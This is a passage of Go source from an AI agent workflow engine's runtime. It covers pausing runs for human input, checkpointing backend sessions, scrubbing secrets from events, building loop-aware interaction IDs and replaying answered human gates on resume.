		eventExtra["await"] = true
	}
	if err := e.doPause(rs, nodeID, ni.Questions, eventExtra, pi); err != nil {
		// PauseRun may have committed despite the error. Never delete the
		// new blob (ADR-089). Keep A and the previous pause blob.
		return err
	}
	if oldPause != "" && oldPause != rs.pauseSessionRef {
		e.deleteSessionBlob(rs.ctx, rs.runID, oldPause)
	}
	// A pause for a human is a supervised checkpoint: the node execution
	// resumed from it starts a tool-step budget of its own, charged only the
	// turns after the pause — as a cold resume, whose executor holds no
	// budget, already is.
	if b, ok := e.executor.(toolStepBudgetEnder); ok {
		b.EndToolStepBudget(rs.runID, nodeID)
	}
	return ErrRunPaused
}

// toolStepBudgetEnder is the optional interface ClawExecutor implements so
// a pause for a human ends the paused node execution's tool-step budget.
type toolStepBudgetEnder interface {
	EndToolStepBudget(runID, nodeID string)
}

// pauseInfo bundles the optional backend-side state captured at pause
// time. It travels into the checkpoint so resume can either re-invoke
// the backend with the original session ID (CLI backends) or replay the
// persisted conversation (claw).
type pauseInfo struct {
	ApprovalClaim    *store.ToolApprovalClaim
	BackendSessionID string
	// BackendSessionFingerprint is the provider fingerprint of
	// BackendSessionID: without it a `session: fork` resume is refused
	// the session the pause just recorded (shouldDropSessionFork drops a
	// fork of unknown provenance).
	BackendSessionFingerprint string
	BackendName               string
	BackendConversation       json.RawMessage
	BackendPermissionInput    json.RawMessage
	BackendPendingToolUseID   string
	// BackendCommandNarrowing is the marshalled delegate.CommandNarrowingState
	// the paused generation held (#1717): checkpointed beside the
	// conversation so the resumed generation re-pins the bound.
	BackendCommandNarrowing json.RawMessage
	// BackendSessionStranded is the sandbox-mirror stranding fact (#2461):
	// the checkpointed conversation is a stranded crossing's own turns, so
	// the crossing resumed from this pause keeps its captures out of the
	// session store.
	BackendSessionStranded bool
	BackendSessionStateRef string
	// Kind tags the written Interaction (store.InteractionKindAwait for
	// an await_answers tool escalation, "" for ordinary blocking pauses).
	Kind string
	// Turns carries the accumulated companion↔human dialogue for a review
	// gate (interaction: review). doPause stamps it onto the written
	// Interaction so the whole thread re-renders on resume. Nil for
	// ordinary single-shot human pauses.
	Turns []store.InteractionTurn
	// RecoveryPause marks a pause the recovery dispatcher wrote for a node
	// whose execution failed (RecoveryPauseForHuman). The node still owes
	// its work, so resume re-executes it instead of taking the answers as
	// its output. RecoveryCode is the classified failure (AUTH_FAILED, …).
	RecoveryPause bool
	RecoveryCode  ErrorCode
}

// drainOperatorMessagesForPause empties the run's operator-queued
// chat-message inbox at pause time — run-scoped messages plus the ones
// scoped to the PAUSING node, never a message tagged for another node
// (a supervisor's steering for `campaign` must not be folded into an
// unrelated human node's resume prompt) — and returns the texts in
// FIFO order. Used by the claude_code / codex pause path — those
// backends can't accept mid-session stdin, so the operator's intent
// rides on the resume system prompt. Each transition emits a
// user_message_delivered event through the engine's event observer
// so WS subscribers (the studio chatbox) update their badge.
//
// Side-effect: before returning, every SkillRef attached to a drained
// message is mirrored into the run's .claude/skills/ directory via
// MirrorSingleSkill. Sticky — the skill stays loaded for the rest of
// the run. Mirror failures log at warn level but don't block the
// drain (the agent will see the text without the skill in those
// cases; the operator surfaces the gap via the catalog endpoint).
func (e *Engine) drainOperatorMessagesForPause(ctx context.Context, runID, nodeID string) []string {
	msgs, _, _ := store.DrainPendingMessagesForNode(ctx, e.store, e.onEvent, runID, nodeID)
	if len(msgs) == 0 {
		return nil
	}
	// The attach path runs mid-run, OUTSIDE the run-start mirror sequence, so
	// it opens its own pass — from the SAME trust the sequence used, never
	// from nothing. A passless call answers untrusted (the refusal), and an
	// untrusted run's attach then refuses the write rather than routing it
	// through the checkout. A failure to open the handle fails closed the
	// same way: the text is delivered without the skill, and the warn names
	// the gap.
	var attachPass *mirrorPass
	if hasSkillRefs(msgs) {
		p, perr := newMirrorPass(e.workDir, e.trust)
		if perr != nil {
			if e.logger != nil {
				e.logger.Warn("queued-message skill mirror unavailable: open workspace handle: %v", perr)
			}
		} else {
			attachPass = p
			defer attachPass.Close()
		}
	}
	texts := make([]string, 0, len(msgs))
	for _, m := range msgs {
		texts = append(texts, m.Text)
		for _, ref := range m.SkillRefs {
			if attachPass == nil {
				break
			}
			if err := MirrorSingleSkill(e.workDir, e.bundle, ref, attachPass, e.logger); err != nil && e.logger != nil {
				e.logger.Warn("queued-message skill mirror failed: ref=%s err=%v", ref, err)
			}
		}
	}
	return texts
}

// hasSkillRefs reports whether any drained message carries a skill to mirror.
func hasSkillRefs(msgs []store.QueuedUserMessage) bool {
	for _, m := range msgs {
		if len(m.SkillRefs) > 0 {
			return true
		}
	}
	return false
}

// answersEventData is the human_answers_recorded payload: the answers
// scrubbed like a node's output, the interaction's id as is.
func answersEventData(scrub func(map[string]any) map[string]any, interactionID string, answers map[string]any) map[string]any {
	data := scrub(map[string]any{"answers": answers})
	data["interaction_id"] = interactionID
	return data
}

// pauseEventData is the human_input_requested payload — an observational
// sink, scrubbed whole like a node's output: the questions and the extras (a
// human node's rendered instructions). The interaction and the checkpoint
// keep the questions as they are: the run needs them.
func (e *Engine) pauseEventData(interactionID string, questions, extra map[string]any) map[string]any {
	data := map[string]any{"questions": questions}
	for k, v := range extra {
		data[k] = v
	}
	data = e.scrubForEvent(data)
	data["interaction_id"] = interactionID
	return data
}

// scrubForEvent scrubs event data that carries model- or operator-written
// text (a question, a router's reasoning, a review verdict, recorded answers)
// with the executor's SecretScrubber, when it has one — a copy: what the run
// keeps stays whole.
func (e *Engine) scrubForEvent(data map[string]any) map[string]any {
	if scrubber, ok := e.executor.(SecretScrubber); ok {
		return scrubber.ScrubOutput(data)
	}
	return data
}

// doPause is the unified implementation for pausing a run. It writes the
// interaction record, emits pause events, and saves the checkpoint.
func (e *Engine) doPause(rs *runState, nodeID string, questions map[string]any, eventExtra map[string]any, info pauseInfo) error {
	// Record what the node leaves on disk BEFORE the run is persisted as
	// paused. A paused run is rewindable, and an agent that writes ten
	// files and then asks a question has left them there with nothing
	// recording that the run put them there — so a scoped rewind would
	// have to leave them, and the replayed node would meet its own
	// production. It also opens the pause interval, the one window in
	// which nothing of the run executes and a workspace change is
	// therefore demonstrably not the run's.
	//
	// Free when the node wrote nothing: the capture dedupes against an
	// identical parent, which is the ordinary case at a human gate.
	e.capturePauseBoundary(rs, nodeID)
	// Create one stable interaction per logical loop execution. A scalar
	// max(loop counters) is insufficient when a human node belongs to
	// multiple loops: {plan=2, kit=1} and {plan=2, kit=2} both collapse to
	// iteration 2 and the second pause overwrites the first interaction.
	interactionID := e.interactionIDForPause(rs.runID, nodeID, rs.loopCounters)
	if run := rs.delegateHandoffRun; run != nil && run.ResumePauseHandoff != nil {
		// The parked continuation is its own conversation: a handoff-scoped
		// pause must not collide with the node's first pause interaction.
		interactionID += "-" + run.ResumePauseHandoff.ID
	}
	if len(info.BackendPermissionInput) != 0 {
		// Each exact call needs a distinct approval, even when the same
		// node pauses again before leaving this execution.
		interactionID += "_approval_" + newSessionRef()
	}
	// Drain operator-queued chatbox messages and stamp them onto the
	// interaction questions under a reserved key. The resume path
	// reads the same key and folds the messages into the system
	// prompt so claude_code / codex (which can't accept mid-session
	// stdin) still see the operator's intent. claw drains the same
	// inbox between agent iterations (model.StoreInboxBinder), so on
	// most runs the queue is already empty by the time we land here.
	if queuedTexts := e.drainOperatorMessagesForPause(rs.ctx, rs.runID, nodeID); len(queuedTexts) > 0 {
		if questions == nil {
			questions = map[string]any{}
		}
		questions[delegate.QueuedOperatorMessagesKey] = queuedTexts
	}
	if len(info.BackendPermissionInput) != 0 {
		questions[permission.ApprovalInteractionKey] = interactionID
	}
	interaction := &store.Interaction{
		ID:          interactionID,
		RunID:       rs.runID,
		NodeID:      nodeID,
		Kind:        info.Kind,
		RequestedAt: time.Now().UTC(),
		Questions:   questions,
		Turns:       info.Turns,
	}
	if err := e.store.WriteInteraction(rs.ctx, interaction); err != nil {
		return fmt.Errorf("runtime: write interaction: %w", err)
	}

	if err := e.emit(rs.ctx, rs.runID, store.EventHumanInputRequested, nodeID, e.pauseEventData(interactionID, questions, eventExtra)); err != nil {
		return err
	}

	// Emit run_paused. Its seq opens the pause instance: every claim of it
	// emits a run_resumed after it, every earlier claim one before it.
	pausedEvt, err := e.emitPersisted(rs.ctx, rs.runID, store.EventRunPaused, nodeID, nil)
	if err != nil {
		return err
	}

	// Atomically save checkpoint and set status to paused in a single write.
	cp := buildCheckpoint(rs, nodeID)
	// Whole milliseconds: what every store keeps, so the time a resume
	// reads back is the one the pause wrote.
	pausedAt := time.Now().UTC().Truncate(time.Millisecond)
	cp.PausedAt = &pausedAt
	cp.InteractionID = interactionID
	cp.InteractionQuestions = questions
	cp.BackendSessionID = info.BackendSessionID
	cp.BackendSessionFingerprint = info.BackendSessionFingerprint
	cp.BackendName = info.BackendName
	cp.BackendConversation = info.BackendConversation
	cp.BackendPermissionInput = info.BackendPermissionInput
	cp.BackendPendingToolUseID = info.BackendPendingToolUseID
	cp.BackendCommandNarrowing = info.BackendCommandNarrowing
	cp.BackendSessionStranded = info.BackendSessionStranded
	cp.BackendSessionStateRef = info.BackendSessionStateRef
	cp.RecoveryPause = info.RecoveryPause
	cp.RecoveryCode = string(info.RecoveryCode)
	paused := false
	if run := rs.delegateHandoffRun; run != nil && run.ResumePauseHandoff != nil {
		bank := store.AsResumePauseHandoffStore(e.store)
		if bank == nil {
			return errors.New("runtime: store cannot replace a resume pause handoff")
		}
		changed, err := bank.ReplaceResumePauseHandoff(rs.ctx, rs.runID, run.ResumePauseHandoff.ID, cp)
		if err != nil {
			return fmt.Errorf("runtime: replace resume pause handoff: %w", err)
		}
		if !changed {
			return store.ErrRunConflict
		}
		run.ResumePauseHandoff = nil
		rs.delegateHandoffCheckpoint = nil
		paused = true
	}
	if info.ApprovalClaim != nil {
		spender := store.AsToolApprovalSpender(e.store)
		won, err := spender.CommitToolApprovalContinuation(rs.ctx, rs.runID, *info.ApprovalClaim, cp)
		if err != nil {
			return fmt.Errorf("runtime: commit approval pause: %w", err)
		}
		if !won {
			return fmt.Errorf("%w: approval pause lost its resume claim", ErrResumeSuperseded)
		}
		paused = true
	}
	if !paused {
		if err := e.store.PauseRun(rs.ctx, rs.runID, cp); err != nil {
			return fmt.Errorf("runtime: pause run: %w", err)
		}
	}
	// Persisted: a warm-eligible pause's sandbox is offered to the warm
	// holder at the teardown that follows (ADR-183).
	e.notePause(rs, nodeID, interactionID, info, pausedEvt)
	return nil
}

// ---------------------------------------------------------------------------
// Loop helpers
// ---------------------------------------------------------------------------

// interactionIDForPause returns the durable ID for a human interaction.
//
// Nodes outside loops and the first (all-zero) execution keep the historical
// `<run>_<node>` ID. A node in exactly one active loop keeps the historical
// `<run>_<node>_<iteration>` form. When several loops contain the node, the
// complete, lexicographically stable iteration path is encoded as a
// filesystem-safe suffix. This mirrors execution-ID disambiguation while
// preserving existing IDs wherever the scalar counter was already unique.
func (e *Engine) interactionIDForPause(runID, nodeID string, loopCounters map[string]int) string {
	base := fmt.Sprintf("%s_%s", runID, nodeID)
	iteration := e.currentLoopIteration(nodeID, loopCounters)
	iterationPath := e.currentLoopIterationPath(nodeID, loopCounters)
	if iteration <= 0 || iterationPath == "" {
		return base
	}
	if !strings.Contains(iterationPath, ";") {
		return fmt.Sprintf("%s_%d", base, iteration)
	}
	encodedPath := base64.RawURLEncoding.EncodeToString([]byte(iterationPath))
	return fmt.Sprintf("%s_loops_%s", base, encodedPath)
}

// currentLoopIteration returns the current loop iteration for a node.
// If the node participates in multiple loops, returns the max counter.
// Returns 0 if the node is not in any loop.
func (e *Engine) currentLoopIteration(nodeID string, loopCounters map[string]int) int {
	maxIter := 0
	// Loop body membership is the authoritative signal — a node is "inside"
	// loop L iff it's reachable from L's entry within L.Body. The snapshot
	// reducer also consumes `iteration_path` (see currentLoopIterationPath
	// below) to disambiguate executions of the same node across nested
	// loops; this scalar `iteration` is retained for the studio's pip strip
	// + the legacy reducer fallback.
	for loopName, loop := range e.workflow.Loops {
		if loop == nil {
			continue
		}
		if !loop.Body[nodeID] {
			continue
		}
		if count, ok := loopCounters[loopName]; ok && count > maxIter {
			maxIter = count
		}
	}
	// Belt-and-suspenders: a node sitting exactly on a loop-bearing edge
	// (the loop's entry or back-edge endpoint) gets counted via the body
	// path above when the compiler marks it as such, but fall back to the
	// edge-endpoint scan for workflows whose Loop.Body is empty (older
	// IRs / hand-written test fixtures).
	for _, edge := range e.workflow.Edges {
		if edge.LoopName == "" {
			continue
		}
		if edge.From == nodeID || edge.To == nodeID {
			if count, ok := loopCounters[edge.LoopName]; ok && count > maxIter {
				maxIter = count
			}
		}
	}
	return maxIter
}

// currentLoopIterationPath returns a stable string encoding of the
// counters of EVERY loop currently containing nodeID. The snapshot
// reducers (backend + studio) use it to build a unique exec_id when a
// node sits in nested loops — observed live: validate_upgrade lives in
// fix_loop ⊂ package_loop ⊂ family_loop, and the single-int iteration
// scheme collapsed pkg N's attempt 0 and pkg N+1's attempt 0 onto the
// same exec because the family_loop counter dominated the max. Encoding
// `family=5,package=0,fix=3` gives each execution attempt a strictly
// unique identity regardless of which loop's counter happens to win.
//
// The encoding is `<loopName>=<count>` segments joined by `;` in
// LEXICOGRAPHIC loop-name order so the same {loops × counters} set
// always renders to the same string (stable across runs, replay-safe).
// Empty string when the node is in zero loops — reducers fall back to
// the scalar `iteration` field.
//
// Edge endpoint membership is also honoured here for the same belt-
// and-suspenders reason as currentLoopIteration: a workflow whose
// Loop.Body is empty (older IRs / hand-written fixtures) still gets a
// usable path keyed on the loop-bearing edges the node touches.
func (e *Engine) currentLoopIterationPath(nodeID string, loopCounters map[string]int) string {
	memberOf := make(map[string]struct{})
	for loopName, loop := range e.workflow.Loops {
		if loop == nil {
			continue
		}
		if loop.Body[nodeID] {
			memberOf[loopName] = struct{}{}
		}
	}
	for _, edge := range e.workflow.Edges {
		if edge.LoopName == "" {
			continue
		}
		if edge.From == nodeID || edge.To == nodeID {
			memberOf[edge.LoopName] = struct{}{}
		}
	}
	if len(memberOf) == 0 {
		return ""
	}
	names := make([]string, 0, len(memberOf))
	for n := range memberOf {
		names = append(names, n)
	}
	sort.Strings(names)
	parts := make([]string, 0, len(names))
	for _, n := range names {
		parts = append(parts, fmt.Sprintf("%s=%d", n, loopCounters[n]))
	}
	return strings.Join(parts, ";")
}

// ctxWithIteration wraps ctx with the current loop iteration for nodeID
// so the executor can stamp Task.Iteration and downstream backends can
// tag their log output as [NodeID#iter/...].
func (e *Engine) ctxWithIteration(ctx context.Context, nodeID string, loopCounters map[string]int) context.Context {
	return model.WithLoopIteration(ctx, e.currentLoopIteration(nodeID, loopCounters))
}

// answeredHumanGateReplay decides whether a failed_resumable /
// cancelled / paused_operator / queued run whose checkpoint anchors on
// a HUMAN node should REPLAY the already-recorded answers instead of
// re-executing the node: the store carries a non-retired ANSWERED
// blocking-pause interaction for THIS iteration of the node, and that
// answer is not stale (the run has not been rewound since it was
// recorded).
//
// This is a PREDICATE only — it performs no transition of its own.
// When it returns true the caller restores the pause pointer off
// r.Checkpoint and routes through resumeFromPauseWithHostInputs, so
// the ENTIRE transition (recordHumanAnswers + human_answers_recorded,
// outputs seeding, materializeHumanArtifact + node_finished, the
// markPreNodeBoundary parked-window close, claimForResume, edge
// selection) is THE pause path's own code. The gate's round-2 HIGH
// (R62a836) landed precisely because a first cut duplicated that
// sequence and drifted; reuse is the fix — there is no second
// mechanism to drift.
//
// The interaction is matched by EXACT ID (interactionIDForPause with
// the checkpoint's loop counters): in a loop each iteration writes a
// distinct interaction, and matching by node alone would reuse an
// older iteration's answer. Freshness rides Run.LastRewindAt — a
// rewind stamps it, and an interaction answered at or before that
// stamp belongs to the execution the rewind replaced (gate finding
// Rac891d); rewind's RetireInteractions(includeBlocking=true) is the
// sibling refusal.
//
// A non-empty callerAnswers map (an explicit `--answer` on the failed
// resume, gate finding R60aa7e) wins over the stored one and is what
// recordHumanAnswers writes back — so the correction is persisted
// through the SAME write + `human_answers_recorded` event the pause
// path uses.
func (e *Engine) answeredHumanGateReplay(ctx context.Context, r *store.Run, callerAnswers map[string]any) (map[string]any, bool) {
	if e == nil || r == nil || r.Checkpoint == nil {
		return nil, false
	}
	restartNodeID := r.Checkpoint.NodeID
	if restartNodeID == "" {
		return nil, false
	}
	node, ok := e.workflow.Nodes[restartNodeID]
	if !ok {
		return nil, false
	}
	hn, ok := node.(*ir.HumanNode)
	if !ok {
		return nil, false
	}
	// Only the default blocking-pause interaction is safe to replay.
	// Review / LLM / auto interactions carry additional protocol state
	// (turns, agent verdicts) that a stored answers map cannot
	// represent; their own resume paths handle them.
	if hn.Interaction != ir.InteractionHuman && hn.Interaction != ir.InteractionNone {
		return nil, false
	}
	expectedID := e.interactionIDForPause(r.ID, restartNodeID, r.Checkpoint.LoopCounters)
	in, loadErr := e.store.LoadInteraction(ctx, r.ID, expectedID)
	if loadErr != nil || in == nil {
		return nil, false
	}
	if in.NodeID != restartNodeID || in.RetiredAt != nil || in.AnsweredAt == nil {
		return nil, false
	}
	if in.Kind != "" {
		return nil, false
	}
	if len(in.Answers) == 0 {
		return nil, false
	}
	// Freshness: an interaction answered at or before the last rewind
	// belongs to the execution the rewind replaced. Reusing it would
	// re-decide the very gate the operator rewound to reconsider.
	if r.LastRewindAt != nil && !in.AnsweredAt.After(*r.LastRewindAt) {
		return nil, false
	}
	// A rewind older than the stamp — a pre-LastRewindAt binary — left
	// neither the timestamp nor a retired interaction; the run_rewound
	// event in the append-only timeline is the only witness it left.
	// Any rewind AFTER the answer refuses the replay, so an operator
	// resuming a run rewound by an older engine is re-asked instead of
	// silently continuing on the decision they rewound to reconsider.
	if r.LastRewindAt == nil {
		rewoundAfter, err := e.rewoundAfterAnswer(ctx, r.ID, *in.AnsweredAt)
		if err != nil {
			if e.logger != nil {
				e.logger.Warn("runtime: run %q: cannot read the timeline for a rewind marker (%v); re-asking the human gate", r.ID, err)
			}
			return nil, false
		}
		if rewoundAfter {
			return nil, false
		}
	}
	// Restore the pause pointer off the checkpoint so the pause path's
	// claimForResume → consumePausePointer pair works unchanged: the
	// first attempt consumed it when it claimed the run, and the
	// pointer is what makes this a REPLAY of that pause rather than a
	// fresh ask.
	r.Checkpoint.InteractionID = expectedID
	if len(callerAnswers) > 0 {
		// recordHumanAnswers writes non-empty answers over the stored
		// ones (its empty-guard only protects a fresh interaction from
		// an empty map) and emits human_answers_recorded — the
		// correction rides the pause path's own audit trail.
		return cloneResumeInputs(callerAnswers), true
	}
	return cloneResumeInputs(in.Answers), true
}

// gateReplayAllowed reports whether the caller's resume contract permits
// the gate-replay status flip. A durable mission resume narrows its claim
// CAS to one exact source status (expectedResumeStatus); any non-empty
// expectedResumeStatus therefore refuses the flip outright. The arms that
// consult this predicate always hold a run whose CURRENT status differs
// from the narrowed one, so flipping into the expected status would
// MANUFACTURE it rather than observe it — laundering a cancelled or
// otherwise-moved run into a claim the CAS should reject (R132d97).
// Missions whose narrowed status IS paused_waiting_human reach the
// paused_waiting_human arm directly, where the wedged-recovery consult
// runs without a flip and is not gated on the caller's contract.
func (e *Engine) gateReplayAllowed() bool {
	return e.expectedResumeStatus == ""
}

// replayAnsweredGate routes an answered gate's replay through the pause
// path. An in-process resume first flips the run back to
// paused_waiting_human — a compare-and-set on the status it read — and the
// pause path then claims it from there. The flip states NO error text — a
// transition into a non-failure status must not forge a failure message into
// Run.Error (every other non-failure CAS in the tree passes ""), and the
// replay rationale lives in the log line instead. If the replay then dies
// before the claim, the run parks paused_waiting_human with an honest empty
// Error the operator can retry, rather than a status note posing as the
// failure diagnosis. A delivery's resume is not flipped at all: the pause
// path claims it first (claimsFirst), from the status it read, and a run
// that never reads paused cannot be queued again under the replay's writes.
func (e *Engine) replayAnsweredGate(ctx context.Context, r *store.Run, replayAnswers, hostInputs map[string]any, preparedArtifacts *resumeArtifactState) error {
	runID := r.ID
	if e.logger != nil {
		e.logger.Info("runtime: run %q: answered human gate replay — reusing the recorded answer through the pause path (%s)", runID, r.Status)
	}
	if !e.claimsFirst(r) {
		flipCtx, flipCancel := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
		changed, ferr := e.store.UpdateRunStatusIf(flipCtx, runID, store.RunStatusPausedWaitingHuman, "", []store.RunStatus{r.Status})
		flipCancel()
		if ferr != nil {
			return fmt.Errorf("runtime: flip %s to paused for gate replay: %w", runID, ferr)
		}
		if !changed {
			return fmt.Errorf("runtime: run %q changed status during gate replay; refusing duplicate resume", runID)
		}
		r.Status = store.RunStatusPausedWaitingHuman
	}
	return e.resumeFromPauseWithHostInputs(ctx, r, replayAnswers, hostInputs, preparedArtifacts)
}

// rewoundAfterAnswer reports whether the run's timeline carries a
// run_rewound event newer than answeredAt — the marker a rewind writes
// even when it predates the Run.LastRewindAt stamp, which is how the
// first resume under this engine recognises a run rewound by an older
// binary.
func (e *Engine) rewoundAfterAnswer(ctx context.Context, runID string, answeredAt time.Time) (bool, error) {
	events, err := e.store.LoadEvents(ctx, runID)
	if err != nil {
		return false, fmt.Errorf("runtime: load events of run %q: %w", runID, err)
	}
	for _, ev := range events {
		if ev.Type == store.EventRunRewound && ev.Timestamp.After(answeredAt) {
			return true, nil
		}
	}
	return false, nil
}

// restampWorkflowSource refreshes Run.WorkflowSource to the text this
// resume is about to execute.
//
// Without it, `rewind --auto` compares against the source as it was at
// the ORIGINAL launch, so every iteration re-reports the edits of the
// previous ones: the second rewind of a session drops three nodes where
// one was needed, the third more, and the cost grows monotonically —
// precisely the loop the feature exists to cheapen.
//
// The source is refreshed only when the engine holds a different value. A
// forced resume also persists its artifact-compatibility acknowledgement for
// the target revision; an ordinary unchanged resume still touches nothing.
// A format refusal stops the resume instead of executing against a successor.
func (e *Engine) restampWorkflowSource(ctx context.Context, r *store.Run) error {
	src, files := e.recordedSources()
	if r == nil {
		return nil
	}
	sourceChanged := src != "" && (src != r.WorkflowSource || !sameSourceFiles(files, r.WorkflowSources))
	recordArtifactCompatibility := e.forceResume && e.workflowHash != ""
	if !sourceChanged && !recordArtifactCompatibility {
		return nil
	}
	if sourceChanged {
		r.WorkflowSource = src
		// The unit's files follow the main, or go with it: a bot that is
		// one file again records none.
		r.WorkflowSources = files
		if e.workflowHash != "" {
			r.WorkflowHash = e.workflowHash
		}
	}
	if recordArtifactCompatibility {
		// A forced migration accepts one coherent target revision. Cloud
		// runners may know only its hash (the source text and file path are
		// intentionally absent). Clear any stale source in that case: keeping
		// revision A's text beside revision B's hash would make rewind --auto
		// diff against the wrong baseline. An empty source makes auto-rewind
		// fail safely while still allowing later resumes at the accepted hash.
		if src == "" && r.WorkflowHash != e.workflowHash {
			r.WorkflowSource = ""
			r.WorkflowSources = nil
		}
		r.WorkflowHash = e.workflowHash
		r.ArtifactCompatibilityRevision = e.workflowHash
	}
	// Re-read before writing. BOTH call sites run AFTER the resume CAS
	// flipped the run to `running` — and the claim helpers mutate their
	// OWN copy (UpdateRunStatusIf → loadRunRaw), never the caller's `r`,
	// which therefore still carries the pre-claim status. SaveRun writes
	// the whole document, so saving `r` verbatim would silently undo the
	// claim: the run persists as cancelled/paused_* for its entire
	// execution, the FinishedAt that the `running` transition
	// deliberately cleared comes back, and — worst — the
	// duplicate-resume guard falls, letting a second concurrent resume
	// claim the same run id and spawn a second engine on it. (The
	// Checkpoint is NOT part of that argument: a status transition never
	// destroys it — ADR-095 §5.)
	_, fresh, lerr := store.LoadRunWithValueFormat(ctx, e.store, r.ID)
	if lerr != nil {
		if isRunValueFormatRefusal(lerr) {
			return lerr
		}
		if e.logger != nil {
			e.logger.Warn("resume: re-stamp workflow source for %s: reload: %v", r.ID, lerr)
		}
		return nil
	}
	restamp := func(doc *store.Run) error {
		doc.WorkflowSource = r.WorkflowSource
		doc.WorkflowSources = r.WorkflowSources
		doc.WorkflowHash = r.WorkflowHash
		doc.ArtifactCompatibilityRevision = r.ArtifactCompatibilityRevision
		// Preserve every execution-context field from the freshly loaded
		// record. A resume-side authority may have updated that context after
		// the entry snapshot was read. A forced source migration owns only the
		// workflow revision, so patch that one field instead of replacing the
		// whole context with the stale entry copy.
		if recordArtifactCompatibility && doc.ExecutionContext != nil {
			doc.ExecutionContext = doc.ExecutionContext.Clone()
			doc.ExecutionContext.Workflow.WorkflowRevision = e.workflowHash
		}
		return nil
	}
	_ = restamp(fresh) // cannot fail: the error is saveRunOwned's signature
	if err := e.saveRunOwned(ctx, fresh, restamp); err != nil {
		if isRunValueFormatRefusal(err) {
			return err
		}
		if e.logger != nil {
			e.logger.Warn("resume: re-stamp workflow source for %s: %v", r.ID, err)
		}
	}
	return nil
}
